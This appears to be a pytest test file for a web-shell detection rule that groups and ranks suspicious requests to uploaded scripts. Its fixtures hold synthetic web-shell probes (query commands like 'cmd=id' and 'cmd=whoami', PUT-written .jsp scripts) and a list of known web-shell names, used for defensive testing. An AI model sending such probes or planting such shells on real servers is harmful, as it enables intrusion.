    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(6)]
    put = [req(40, "/uploads/z.jsp", method="PUT", status=201, src="203.0.113.9"),
           req(41, "/uploads/z.jsp", src="203.0.113.9")]
    rule = _TinyHot()
    out, held = run_on(rule, history() + leads + put)
    clean(out)
    # the refused write keeps its own high finding, as without the refusal; the group of leads stays a lead, its
    # cited records all leads, and counts the refused leads kept as members
    assert held == 0 and [(m.group_key, m.proposed_lane) for m in out] == [
        ('["web01", "/uploads/z.jsp"]', "high"), ('["web01", "clients"]', "lead")]
    own, roll = out
    assert "the write targeted the script itself" in own.claim
    assert "6 distinct scripts" in roll.claim and "at least" not in roll.claim
    assert {e.get("http.request.method") for e in roll.events} == {"GET"}
    assert any(note.startswith("2 script(s) counted here were not held") for note in roll.notes)
    assert not any("further script(s)" in note for note in roll.notes)
    # refused high members are kept before refused leads and cited: the group is high on a cited high member, and
    # the refused high rows beyond those kept are counted in its notes
    many = [req(50 + i, f"/uploads/b{i}.php?cmd=id", src=f"198.51.100.{i + 40}") for i in range(7)]
    rule = _TinyHot()
    out, _held = run_on(rule, history() + leads + [req(49, "/upload.php", method="POST", src=EDITOR)] + many)
    clean(out)
    [roll] = out
    assert roll.group_key == '["web01", "clients"]' and roll.proposed_lane == "high"
    assert {f"/uploads/b{i}.php" for i in range(5)} <= set(named_in(roll)[:5])
    assert any(note.startswith("4 further script(s)") and "2 of them were at the high lane by their own evidence"
               in note for note in roll.notes)


def test_each_host_is_grouped_on_its_own():
    """A spread scan of one host is its roll-up; a few scripts on another host keep their own findings, and two hosts
    whose scripts pass five only when summed are never grouped."""
    other = [req(10 + i, f"/uploads/o{i}.php?cmd=id", src=f"203.0.113.{i + 1}", host="web02") for i in range(4)]
    third = [req(10 + i, f"/uploads/t{i}.php?cmd=id", src=f"203.0.113.{i + 1}", host="web03") for i in range(3)]
    events = (history() + history(host="web02") + history(host="web03") + live_upload() + spread_scan()
              + other + third)
    _rule, out = run(events)
    clean(out)
    assert [m.group_key for m in out if m.group_key.startswith('["web01"')] == ['["web01", "clients"]']
    assert sorted(m.group_key for m in out if not m.group_key.startswith('["web01"')) == sorted(
        [f'["web02", "/uploads/o{i}.php"]' for i in range(4)] + [f'["web03", "/uploads/t{i}.php"]' for i in range(3)])
    _rule, backward = run(list(reversed(events)))
    assert view(backward) == view(out)


def test_a_host_whose_scripts_were_all_refused_still_reports_them(monkeypatch):
    """The stage volume refuses every row past the hot set: a host none of whose rows was held still reports its
    refused scripts on their own (the strongest five), so a write to a script's own path is never lost."""
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(4)]
    put = [req(40, "/uploads/z.jsp", method="PUT", status=201, src="203.0.113.9", host="web02"),
           req(41, "/uploads/z.jsp", src="203.0.113.9", host="web02")]
    rule = _TinyHot()
    out, held = run_on(rule, history() + history(host="web02") + leads + put)
    clean(out)
    assert held == 0 and rule.capped == 1
    assert [(m.group_key, m.proposed_lane) for m in out] == [
        *((f'["web01", "/uploads/a{i}.php"]', "lead") for i in range(4)), ('["web02", "/uploads/z.jsp"]', "high")]
    assert "the write targeted the script itself" in out[-1].claim
    # a refused pool of more than five with no held member is grouped as a held one would be: the five kept are
    # counted, named and cited, and the other three counted by evidence
    many = [req(50 + i, f"/uploads/m{i}.php?cmd=id", src=f"198.51.100.{i + 1}", host="web03") for i in range(8)]
    rule = _TinyHot()
    out, held = run_on(rule, history() + history(host="web03") + leads + many)
    clean(out)
    [web03] = [m for m in out if m.group_key.startswith('["web03"')]
    assert web03.group_key == '["web03", "clients"]' and web03.proposed_lane == "lead"
    assert "at least 5 distinct scripts" in web03.claim
    assert named_in(web03) == [f"/uploads/m{i}.php" for i in range(5)]
    assert any(note.startswith("3 further script(s)") and "3 rest on a command in a query parameter alone" in note
               for note in web03.notes)


@pytest.mark.parametrize("query, lane", [("", "lead"), ("?cmd=id", "high")])
def test_short_history_keeps_an_upload_link_for_a_script_answered_once_with_no_client(query, lane):
    """A script answered once, in a log that records no client, after an upload within the hour: with less than a
    day of the host's log read, the link is kept (it may be the same client's) and the lane is as with full history."""
    events = [req(0, "/upload.php", method="POST", src=None), req(1, f"/uploads/s.php{query}", src=None)]
    rule, out = run(events)
    clean(out)
    assert [(m.group_key, m.proposed_lane) for m in out] == [('["web01", "/uploads/s.php"]', lane)]
    assert "the upload records no client, so which client sent it is unknown" in out[0].claim
    assert not any("were not linked" in r for r in rule.limit_reasons())


def test_a_roll_up_never_calls_an_upload_of_unknown_relation_another_clients():
    """The roll-up's note names the pool of scripts linked by an upload not shown to be their own client's (another
    recorded client's, or one where a request records no client), never "another client's" alone."""
    scan = [req(10 + i, f"/uploads/p{i:02d}.php?cmd=id", src=None) for i in range(8)]
    _rule, out = run(history() + live_upload() + scan)
    clean(out)
    [roll] = out
    assert roll.group_key == '["web01", "clients"]'
    assert not any("another client's upload" in note for note in roll.notes)
    assert any("linked only by an upload not shown to be their own client's" in note for note in roll.notes)


@pytest.mark.parametrize("commands, lane", [(False, "lead"), (True, "high")])
def test_short_history_keeps_an_upload_link_where_a_request_records_no_client(commands, lane):
    """With less than a day of the host's log read, an upload is linked only when it may be the same client's: a
    request that records no client may be, so the link is kept and called neither the same nor another client's."""
    query = ("?cmd=id", "?cmd=whoami") if commands else ("", "")
    events = [req(0, "/upload.php", method="POST", src=None), req(1, f"/uploads/s.php{query[0]}", src=None),
              req(2, f"/uploads/s.php{query[1]}", src=None)]
    rule, out = run(events)
    clean(out)
    [m] = out
    assert m.proposed_lane == lane and "records no client" in m.claim
    assert "the same client" not in m.claim and "another client" not in m.claim
    assert "the upload records no client, so which client sent it is unknown" in m.claim
    assert not any("short_history" in r or "were not linked" in r for r in rule.limit_reasons())
    _rule, backward = run(list(reversed(events)))
    assert [(b.group_key, b.proposed_lane) for b in backward] == [(m.group_key, m.proposed_lane)]


@pytest.mark.parametrize("upload_src, script_src", [(None, ATTACKER), ("198.51.100.9", None)])
def test_short_history_keeps_an_upload_link_when_either_side_records_no_client(upload_src, script_src):
    events = [req(0, "/upload.php", method="POST", src=upload_src), req(1, "/uploads/s.php?cmd=id", src=script_src),
              req(2, "/uploads/s.php?cmd=whoami", src=script_src)]
    _rule, out = run(events)
    clean(out)
    [m] = out
    assert m.proposed_lane == "high" and "the same client" not in m.claim and "another client" not in m.claim
    assert ("the upload records no client, so which client sent it is unknown" if upload_src is None else
            "it came from 198.51.100.9 and the first answer records no client, so whether one client sent both is "
            "unknown") in m.claim


def test_a_refused_write_is_reported_on_its_own_even_when_the_refused_rows_join_a_group(monkeypatch):
    """The stage volume refuses rows past the hot set while a scan fills the weak pool: a refused script linked by a
    write to its own path keeps its own high finding, and a refused high member is never folded into a group whose
    cited records are all leads."""
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(6)]
    upload = [req(30, "/upload.php", method="POST", src=EDITOR)]
    linked = [req(31 + i, f"/uploads/b{i}.php?cmd=id", src=f"198.51.100.{i + 20}") for i in range(2)]
    put = [req(40, "/uploads/z.jsp", method="PUT", status=201, src="203.0.113.9"),
           req(41, "/uploads/z.jsp", src="203.0.113.9")]
    rule = _TinyHot()
    out, held = run_on(rule, history() + leads + upload + linked + put)
    clean(out)
    assert held == 0
    lanes = {m.group_key: m.proposed_lane for m in out}
    assert lanes == {'["web01", "/uploads/z.jsp"]': "high", '["web01", "clients"]': "high"}
    roll = next(m for m in out if m.group_key == '["web01", "clients"]')
    # the refused high rows are cited members, so the group's lane rests on cited records
    assert "8 distinct scripts" in roll.claim and "at least" not in roll.claim
    assert named_in(roll)[:2] == ["/uploads/b0.php", "/uploads/b1.php"]
    assert {"/uploads/b0.php?cmd=id", "/uploads/b1.php?cmd=id"} <= {e.get("url.original") for e in roll.events}
    z = next(m for m in out if m.group_key == '["web01", "/uploads/z.jsp"]')
    assert "the write targeted the script itself" in z.claim and "PUT" in {e.get("http.request.method") for e in z.events}


def test_a_scans_refused_high_rows_never_push_out_a_refused_own_upload_link(monkeypatch):
    """Of a host's refused rows only the strongest five are kept in memory: one linked by its own client's upload is
    kept before a scan's refused high rows (another client's upload and a command), so it keeps its own finding."""
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    scan = [req(10 + i * 0.1, f"/uploads/p{i:02d}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(10)]
    own = [req(30, "/upload.php", method="POST", src="203.0.113.77"), req(31, "/uploads/z_own.php", src="203.0.113.77")]
    rule = _TinyHot()
    out, held = run_on(rule, history() + live_upload() + scan + own)
    clean(out)
    assert held == 0 and rule.capped == 7
    lanes = {m.group_key: m.proposed_lane for m in out}
    assert lanes == {'["web01", "/uploads/z_own.php"]': "lead", '["web01", "clients"]': "high"}
    mine = next(m for m in out if m.group_key == '["web01", "/uploads/z_own.php"]')
    assert "the same client sent an upload-style request, POST /upload.php (status 200)" in mine.claim
    roll = next(m for m in out if m.group_key == '["web01", "clients"]')
    assert any(note.startswith("1 further script(s) requested once on this host were not held") for note in roll.notes)
    assert "/uploads/z_own.php" not in named_in(roll)


def test_refused_high_rows_join_the_pool_as_held_ones_would(monkeypatch):
    """Four held leads and two refused high rows: six of a kind are grouped, as when every row is held, and the high
    rows are cited, so the group is high on cited records."""
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(4)]
    linked = [req(31 + i, f"/uploads/b{i}.php?cmd=id", src=f"198.51.100.{i + 20}") for i in range(2)]
    rule = _TinyHot()
    out, held = run_on(rule, history() + leads + [req(30, "/upload.php", method="POST", src=EDITOR)] + linked)
    clean(out)
    assert held == 0 and rule.capped == 2
    [roll] = out
    assert (roll.group_key, roll.proposed_lane) == ('["web01", "clients"]', "high") and "6 distinct scripts" in roll.claim
    assert named_in(roll)[:2] == ["/uploads/b0.php", "/uploads/b1.php"]
    monkeypatch.undo()
    _rule, whole = run(history() + leads + [req(30, "/upload.php", method="POST", src=EDITOR)] + linked)
    assert [(m.group_key, m.proposed_lane) for m in whole] == [(roll.group_key, roll.proposed_lane)]


def _refuse_singles(monkeypatch):
    """The stage volume refuses every row of scripts requested once past the hot set."""
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)


def test_refused_writes_past_five_are_their_own_cited_group_and_never_lift_held_leads(monkeypatch):
    """Four held command-only leads and eight refused writes to their own paths: the writes form their own group,
    which cites the strongest kept and counts the rest by evidence; the leads keep their own findings at lead, as
    when every row is held."""
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(4)]
    events = history() + leads + put_scan(8)
    _refuse_singles(monkeypatch)
    rule = _TinyHot()
    out, held = run_on(rule, events)
    clean(out)
    assert held == 0 and rule.capped == 8
    monkeypatch.undo()
    whole, _held = run_on(_LargeHot(), events)
    lanes = sorted((m.group_key, m.proposed_lane) for m in out)
    assert lanes == sorted((m.group_key, m.proposed_lane) for m in whole) == sorted(
        [(f'["web01", "/uploads/a{i}.php"]', "lead") for i in range(4)] + [('["web01", "clients"]', "high")])
    roll = next(m for m in out if m.group_key == '["web01", "clients"]')
    assert "5 distinct scripts" in roll.claim and "the requests of 5 of at least 5 scripts are cited" in roll.claim
    assert sum(e.get("http.request.method") == "PUT" for e in roll.events) == 5
    assert named_in(roll) == [f"/uploads/w{a:04d}.jsp" for a in range(5)]
    assert any(note.startswith("5 script(s) counted here were not held for grouping") for note in roll.notes)
    assert any(note.startswith("3 further script(s) requested once on this host were not held")
               and "by evidence: 3 followed a 2xx write to its own path" in note for note in roll.notes)
    assert not any("/uploads/a" in path for path in named_in(roll))


def test_a_refused_scan_row_is_never_pushed_out_by_refused_writes(monkeypatch):
    """Each kind keeps its own strongest refused rows: five refused writes never evict a refused command lead, and
    with each kind at five or fewer, every script keeps its own finding, as when every row is held."""
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(4)]
    late = [req(20, "/uploads/b0.php?cmd=id", src="198.51.100.30")]
    events = history() + leads + late + put_scan(5)
    _refuse_singles(monkeypatch)
    rule = _TinyHot()
    out, held = run_on(rule, events)
    clean(out)
    assert held == 0 and rule.capped == 6
    monkeypatch.undo()
    whole, _held = run_on(_LargeHot(), events)
    expected = sorted([(f'["web01", "/uploads/a{i}.php"]', "lead") for i in range(4)]
                      + [('["web01", "/uploads/b0.php"]', "lead")]
                      + [(f'["web01", "/uploads/w{a:04d}.jsp"]', "high") for a in range(5)])
    assert sorted((m.group_key, m.proposed_lane) for m in out) == sorted(
        (m.group_key, m.proposed_lane) for m in whole) == expected


def test_mission_scale_refusals_stay_exactly_counted_with_bounded_kept_rows(monkeypatch):
    """Thousands of refused writes beside a refused scan: every refused row is counted by its evidence, exactly, and
    no more than five rows of each kind are kept per host."""
    from romulus.detect import web_access_shell
    seen = []
    original = web_access_shell._Singles.close

    def close(self):
        seen.append(self)
        return original(self)
    monkeypatch.setattr(web_access_shell._Singles, "close", close)
    _refuse_singles(monkeypatch)
    leads = [req(5 + i * 0.01, f"/uploads/a{i:03d}.php?cmd=id", src=f"203.0.113.{i % 200 + 1}") for i in range(300)]
    events = history() + leads + put_scan(2000, start=40, fmt="2001:db8::{:x}")
    rule = _TinyHot()
    out, held = run_on(rule, events)
    clean(out)
    assert held == 0 and rule.capped == 2296
    [singles] = seen
    assert sum(singles.refused["web01"]) == 2296 and singles.refused["web01"] == [296, 0, 0, 2000]
    assert [len(rows) for rows in singles.kept["web01"]] == [5, 5]
    [roll] = [m for m in out if m.group_key == '["web01", "clients"]']
    assert roll.proposed_lane == "high"
    # four held leads, five kept leads and five kept writes are counted, and the other 2286 by evidence in the notes:
    # 2300 in all
    assert "at least 14 distinct scripts" in roll.claim
    assert sum(e.get("http.request.method") == "PUT" for e in roll.events) == 5
    [rest] = [note for note in roll.notes if "further script(s)" in note]
    assert rest.startswith("2286 further script(s)") and "1995 followed a 2xx write to its own path" in rest
    assert "291 rest on a command in a query parameter alone" in rest


def test_held_and_refused_writes_past_five_are_one_exact_group(monkeypatch):
    """Held and refused writes that pass five only together are one group, counted exactly, and a refused script's
    client that a held one shares is counted once."""
    again = [req(60, "/uploads/x.jsp", method="PUT", status=201, src="203.0.113.1"),
             req(60.1, "/uploads/x.jsp", src="203.0.113.1")]
    events = history() + put_scan(7) + again
    _refuse_singles(monkeypatch)
    rule = _TinyHot()
    out, held = run_on(rule, events)
    clean(out)
    assert held == 0 and rule.capped == 4
    [roll] = out
    assert roll.proposed_lane == "high" and "at least" not in roll.claim
    assert "8 distinct scripts" in roll.claim and "7 different clients" in roll.claim
    assert set(named_in(roll)) == {f"/uploads/w{a:04d}.jsp" for a in range(7)} | {"/uploads/x.jsp"}
    assert not any("further script(s)" in note for note in roll.notes)
    monkeypatch.undo()
    [whole], _held = run_on(_LargeHot(), events)
    assert "8 distinct scripts" in whole.claim and "7 different clients" in whole.claim


@pytest.mark.parametrize("shell", [
    [req(30, "/uploads/s.jsp", method="PUT", status=201, src="198.51.100.66"),
     req(31, "/uploads/s.jsp?cmd=id", src="198.51.100.66")],
    [req(30, "/upload.php", method="POST", src="198.51.100.66"), req(31, "/uploads/s.jsp?cmd=id", src="198.51.100.66")],
], ids=["written", "uploaded"])
def test_a_scanners_own_shell_used_once_is_never_folded_into_its_roll_up(shell):
    """A client probes eight names, then writes or uploads a shell and sends it one command: the probes are its
    roll-up, and the shell its own client put there keeps its own finding at its own lane."""
    names = ["shell", "cmd", "c99", "r57", "wso", "b374k", "up", "x"]
    probes = [req(i * 0.1, f"/uploads/{name}.php?cmd=whoami", src="198.51.100.66") for i, name in enumerate(names)]
    _rule, out = run(history() + probes + shell)
    clean(out)
    own = [m for m in out if m.group_key == '["web01", "/uploads/s.jsp"]']
    roll = [m for m in out if m.group_key == '["web01", "client", "198.51.100.66"]']
    assert len(out) == 2 and len(own) == 1 and len(roll) == 1
    assert own[0].proposed_lane == "high" and roll[0].proposed_lane == "lead"
    assert "198.51.100.66 was answered by 8 distinct scripts" in roll[0].claim
    assert "/uploads/s.jsp" not in named_in(roll[0])


def test_a_refused_own_upload_command_behind_five_refused_writes_is_named(monkeypatch):
    """Of the strong kind's refused rows, one its own client uploaded and sent a command is kept before writes that
    were only requested, so the group names (and counts) it."""
    leads = [req(10 + i, f"/uploads/a{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(4)]
    used = [req(50, "/upload.php", method="POST", src="192.0.2.77"), req(51, "/uploads/u.php?cmd=id", src="192.0.2.77")]
    events = history() + leads + put_scan(5) + used
    _refuse_singles(monkeypatch)
    rule = _TinyHot()
    out, held = run_on(rule, events)
    clean(out)
    assert held == 0 and rule.capped == 6
    roll = next(m for m in out if m.group_key == '["web01", "clients"]')
    assert roll.proposed_lane == "high" and "/uploads/u.php" in named_in(roll)
    # the five kept (the command row and four writes) are counted and named; the fifth write is counted by evidence
    assert "at least 5 distinct scripts" in roll.claim
    assert any(note.startswith("1 further script(s)") and "by evidence: 1 followed a 2xx write to its own path" in note
               for note in roll.notes)
    assert sorted(m.group_key for m in out if m is not roll) == [f'["web01", "/uploads/a{i}.php"]' for i in range(4)]


def _one_address_writes(n, *, start=40, src="203.0.113.9", query="?cmd=id"):
    """One address PUTs n scripts of its own and requests each once."""
    out = []
    for a in range(n):
        path = f"/uploads/w{a:04d}.jsp"
        out += [req(start + a * 0.01, path, method="PUT", status=201, src=src),
                req(start + a * 0.01 + 0.005, path + query, src=src)]
    return out


def _one_address_upload_scan(n, *, start=40, src="203.0.113.9"):
    """One address uploads, then probes n names once each with a command."""
    return [req(start - 1, "/upload.php", method="POST", src=src),
            *(req(start + a * 0.01, f"/uploads/n{a:04d}.php?cmd=id", src=src) for a in range(n))]


_UPLOADED_SHELL = [req(30, "/upload.php", method="POST", src="198.51.100.66"),
                   req(31, "/uploads/s.jsp?cmd=id", src="198.51.100.66")]
_WRITTEN_SHELL = [req(30, "/uploads/s.jsp", method="PUT", status=201, src="198.51.100.66"),
                  req(31, "/uploads/s.jsp?cmd=id", src="198.51.100.66")]


@pytest.mark.parametrize("shell, scanner, count", [
    (_UPLOADED_SHELL, lambda: _one_address_writes(8), 8),
    (_UPLOADED_SHELL, lambda: _one_address_writes(120), 120),
    (_UPLOADED_SHELL, lambda: _one_address_upload_scan(40), 40),
    (_WRITTEN_SHELL, lambda: _one_address_writes(8, query=""), 8),
], ids=["A-8-writes", "B-120-writes", "C-upload-then-40", "D-written-beside-8-writes"])
def test_one_address_writing_many_scripts_never_pulls_another_clients_shell_into_its_group(shell, scanner, count):
    """A shell its own client uploaded or wrote, then sent one command, beside one address that writes or uploads many
    scripts: that address is its own group, and the shell keeps its own high finding, never named in the group."""
    _rule, out = run(history() + shell + scanner())
    clean(out)
    own = [m for m in out if m.group_key == '["web01", "/uploads/s.jsp"]']
    roll = [m for m in out if m.group_key == '["web01", "client", "203.0.113.9"]']
    assert len(out) == 2 and len(own) == 1 and len(roll) == 1
    assert own[0].proposed_lane == "high"
    assert f"203.0.113.9 was answered by {count} distinct scripts" in roll[0].claim
    assert "/uploads/s.jsp" not in named_in(roll[0])
    # the shell's answer is never a cited member (its PUT may be cited as an upload-style request before a probe)
    assert not any(e.get("url.original") == "/uploads/s.jsp?cmd=id" for e in roll[0].events)


def test_a_lone_clients_high_script_is_cited_before_one_clients_many_writes():
    """One group holds one address's many writes and a pool of six other addresses' high scripts: the group cites
    each client's strongest script in turn, so the other addresses are cited, not five writes of one address."""
    upload = [req(39, "/upload.php", method="POST", src=EDITOR)]
    others = [req(40.5 + i * 0.01, f"/uploads/o{i}.php?cmd=id", src=f"198.51.100.{i + 1}") for i in range(6)]
    _rule, out = run(history() + _one_address_writes(8, start=41, query="") + upload + others)
    clean(out)
    [roll] = out
    assert roll.group_key == '["web01", "clients"]' and roll.proposed_lane == "high"
    assert "14 distinct scripts" in roll.claim and "7 different clients" in roll.claim
    cited = named_in(roll)[:5]
    assert cited[0] == "/uploads/w0000.jsp" and cited[1:] == [f"/uploads/o{i}.php" for i in range(4)]
    assert "5 of 7 clients are in cited records" in roll.claim
